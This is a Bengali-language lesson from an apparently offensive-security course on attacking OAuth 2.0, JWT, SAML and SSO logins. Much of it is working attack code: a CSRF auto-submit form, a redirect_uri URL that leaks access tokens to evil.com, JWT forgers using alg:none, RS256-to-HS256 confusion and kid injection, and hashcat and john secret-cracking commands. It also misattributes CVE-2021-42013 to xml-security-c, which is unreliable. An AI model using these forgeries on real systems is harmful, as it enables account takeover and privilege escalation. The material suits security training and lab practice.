# ক্লাস ১২: OAuth 2.0, JWT ও SSO Attack Techniques 🔑

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** HTTP, Web basics, Cryptography basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- OAuth 2.0 flow ও vulnerability
- JWT (JSON Web Token) attacks — alg:none, RS256→HS256
- CSRF in OAuth
- Open Redirect → Token theft
- SAML vulnerability
- SSO bypass techniques

---

## ১. OAuth 2.0 Flow বিশ্লেষণ

```
Normal OAuth Flow (Authorization Code):

1. User → App: "Google দিয়ে Login করুন"
2. App → Google: redirect_uri + client_id + scope + state
3. Google → User: "App কে permission দেবেন?"
4. User approves → Google → App (redirect_uri): ?code=AUTH_CODE&state=...
5. App → Google: code + client_secret (server-to-server)
6. Google → App: access_token + refresh_token
7. App → Google API: access_token দিয়ে user data fetch

Vulnerability Points:
├── state parameter না থাকলে → CSRF
├── redirect_uri validation দুর্বল → token theft
├── implicit flow → token URL এ expose
├── code reuse → authorization code theft
└── scope misconfiguration → overprivileged
```

---

## ২. OAuth CSRF Attack

```python
# OAuth CSRF: state parameter নেই বা validate হয় না

# Attack scenario:
# 1. Attacker তার Google account OAuth flow শুরু করে
# 2. Google → Attacker App redirect_uri?code=ATTACKER_CODE
# 3. Attacker কিন্তু এই URL এ click করে না!
# 4. বদলে, এই URL টা victim কে load করায় (CSRF)
# 5. Victim এর browser থেকে code exchange হয়
# 6. → Victim এর account এ Attacker এর Google account link হয়!

# Proof of Concept:
attacker_oauth_url = "https://vulnerable-app.com/oauth/callback?code=ATTACKER_AUTH_CODE"

# Victim এ CSRF embed করুন:
csrf_html = f"""
<html>
<body onload="document.forms[0].submit()">
<form action="{attacker_oauth_url}" method="GET">
</form>
</body>
</html>
"""

# Impact: Account takeover!
```

---

## ৩. redirect_uri Manipulation

```python
# OpenRedirect → OAuth Token Theft

# Vulnerable server:
# redirect_uri validation: prefix check only
# Allowed: https://app.com/callback
# But accepts: https://app.com/callback.evil.com (prefix match wrong!)
# Or: https://app.com/callback/../../../evil

# Attack:
# Step 1: App এ open redirect খুঁজুন
# https://app.com/go?url=https://evil.com  (সাধারণ open redirect)

# Step 2: OAuth flow তে redirect_uri = open redirect URL দিন
malicious_url = (
    "https://authorization-server.com/auth?"
    "client_id=CLIENT_ID&"
    "redirect_uri=https://app.com/go?url=https://evil.com/steal&"
    "response_type=token&"  # implicit flow — token URL এ আসবে
    "scope=read"
)

# Step 3: Victim এই URL খুলবে
# → Google authorize করবে
# → redirect to: https://app.com/go?url=https://evil.com/steal#access_token=TOKEN
# → app.com → evil.com তে redirect
# → evil.com এ Referrer header বা fragment তে token!
```

---

## ৪. JWT Attacks

### alg:none Attack

```python
import base64, json

# JWT structure: header.payload.signature
# alg:none → signature verify হয় না!

def create_jwt_none(payload):
    header = {"alg": "none", "typ": "JWT"}

    def b64_encode(data):
        return base64.urlsafe_b64encode(
            json.dumps(data).encode()
        ).rstrip(b'=').decode()

    h = b64_encode(header)
    p = b64_encode(payload)

    # No signature!
    return f"{h}.{p}."

malicious_payload = {
    "user": "admin",
    "role": "administrator",
    "exp": 9999999999
}

print(create_jwt_none(malicious_payload))
# → Copy করে Authorization header এ পাঠান!
```

### RS256 → HS256 Attack

```python
# RS256: RSA private key sign, public key verify
# HS256: HMAC — same key sign ও verify

# Attack: server public key (RS256) টা HMAC secret হিসেবে ব্যবহার করি
# Server ভাবে: HS256 algorithm → এটাকে secret হিসেবে public key use করুক
# আমরা public key দিয়ে sign করলে → verify pass হবে!

import jwt  # pip install pyjwt cryptography

# ─── Step 1: Server এর public key পান ─────────────────────
# JWKS endpoint: https://target.com/.well-known/jwks.json
# অথবা certificate থেকে extract করুন

public_key = open("public_key.pem", "rb").read()

# ─── Step 2: alg: HS256 দিয়ে public key দিয়ে sign করুন ──
malicious = {
    "user_id": "1",
    "username": "admin",
    "is_admin": True
}

forged_token = jwt.encode(
    malicious,
    public_key,      # ← public key as HMAC secret!
    algorithm="HS256"
)

print(f"Forged JWT: {forged_token}")
# Authorization: Bearer {forged_token}
```

### JWT Secret Brute Force

```bash
# Weak secret দিয়ে signed JWT crack করুন

# hashcat দিয়ে:
echo "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWxpY2UifQ.SIGNATURE" > jwt.txt
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# john দিয়ে:
john --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256 jwt.txt

# jwt_tool দিয়ে:
python3 jwt_tool.py TOKEN -C -d wordlist.txt

# Common weak secrets:
# "secret", "password", "jwt_secret", company name, ""
```

### JWT kid (Key ID) Injection

```python
# kid = কোন key দিয়ে verify করতে হবে তা specify করে
# Server: database বা filesystem থেকে key load করে
# Attack: kid এ SQL Injection বা Path Traversal!

# SQL Injection via kid:
malicious_header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "' UNION SELECT 'hacked' -- -"
}
# Server: SELECT key FROM keys WHERE id = '...' → returns "hacked"
# তাই আমরা "hacked" দিয়েও sign করলে verify pass!

forged = jwt.encode(payload, "hacked", algorithm="HS256",
                    headers=malicious_header)

# Path Traversal via kid:
path_traversal_kid = "../../dev/null"
# Server reads /dev/null → empty string = key
forged2 = jwt.encode(payload, "", algorithm="HS256",
                     headers={"kid": path_traversal_kid})
```

---

## ৫. SAML Vulnerability (Enterprise SSO)

```xml
<!-- SAML = XML-based SSO (Enterprise: Office365, Salesforce) -->
<!-- Common vulnerabilities: -->

<!-- 1. XML Signature Wrapping (XSW): -->
<!-- Original: -->
<samlp:Response>
  <saml:Assertion ID="valid_id">
    <saml:Subject>alice@company.com</saml:Subject>
    <ds:Signature>VALID_SIGNATURE</ds:Signature>
  </saml:Assertion>
</samlp:Response>

<!-- Attack: Valid assertion copy করে evil assertion যোগ করুন -->
<samlp:Response>
  <saml:Assertion ID="evil_id">
    <saml:Subject>admin@company.com</saml:Subject>  <!-- ← changed! -->
  </saml:Assertion>
  <saml:Assertion ID="valid_id">
    <saml:Subject>alice@company.com</saml:Subject>
    <ds:Signature>VALID_SIGNATURE</ds:Signature>   <!-- ← valid sig -->
  </saml:Assertion>
</samlp:Response>
<!-- Server: signature validate করে valid_id → ok
     কিন্তু পড়ে evil_id → admin login! -->
```

```python
# SAML tool: SAMLRaider (Burp Extension)
# xml-security-c vulnerability: CVE-2021-42013

# saml-decode.py:
import base64, zlib

def decode_saml(b64_encoded):
    compressed = base64.b64decode(b64_encoded)
    try:
        return zlib.decompress(compressed, -15).decode()
    except:
        return compressed.decode()

def encode_saml(xml_string):
    compressed = zlib.compress(xml_string.encode())[2:-4]
    return base64.b64encode(compressed).decode()
```

---

## ৬. SSO Bypass Techniques

```python
# Common SSO bypass scenarios:

# ─── 1. Email Header Injection ────────────────────────────
# IdP → SP token এ email আসে
# যদি email format validate না হয়:
malicious_email = "alice@company.com\nX-Auth-Level: admin"

# ─── 2. Subdomain Takeover → SSO Bypass ──────────────────
# app.company.com → *.company.com trusted
# যদি dangling DNS আছে: test.company.com → শূন্য
# Subdomain takeover করুন → SSO callback receive করুন

# ─── 3. Account Pre-Takeover ─────────────────────────────
# ধাপ ১: victim এর email দিয়ে account তৈরি করুন (password register)
# ধাপ ২: Victim OAuth sign up করে → existing account link হয়
# ধাপ ৩: আপনার register করা password দিয়ে login!

# ─── 4. OAuth State Fixation ─────────────────────────────
# state parameter আপনি fix করতে পারলে CSRF আক্রমণ সম্ভব
```

---

## ৭. Bug Bounty — Real Reports পড়ুন

```
HackerOne/Bugcrowd এর বাস্তব OAuth/JWT reports:
- https://hackerone.com/reports/314808  — Uber OAuth token theft
- https://hackerone.com/reports/55525   — Shopify OAuth redirect_uri
- https://hackerone.com/reports/1108285 — JWT alg confusion
- https://portswigger.net/research/oauth-2-0-security  — PortSwigger

Tools:
├── jwt_tool (github.com/ticarpi/jwt_tool)
├── jwt-cracker (npm)
├── BurpSuite JWT Editor extension
└── SAMLRaider (Burp extension)

Practice:
├── PortSwigger Web Academy → OAuth, JWT labs
└── HackTheBox Web challenges
```

---

## ✅ চেকলিস্ট

- [ ] OAuth 2.0 flow সম্পূর্ণ বুঝি
- [ ] OAuth CSRF exploit করেছি (PortSwigger lab)
- [ ] redirect_uri bypass করতে পারি
- [ ] JWT alg:none token তৈরি করেছি
- [ ] RS256→HS256 attack বুঝি ও করেছি
- [ ] JWT secret brute force করেছি (hashcat)
- [ ] SAML XSW attack concept বুঝি
- [ ] PortSwigger OAuth ও JWT labs সম্পন্ন করেছি

---

[⬅️ Class 11: Advanced Web](class-11.md) | [🏠 হোম](README.md) | [➡️ Class 13: GraphQL Security](class-13.md)
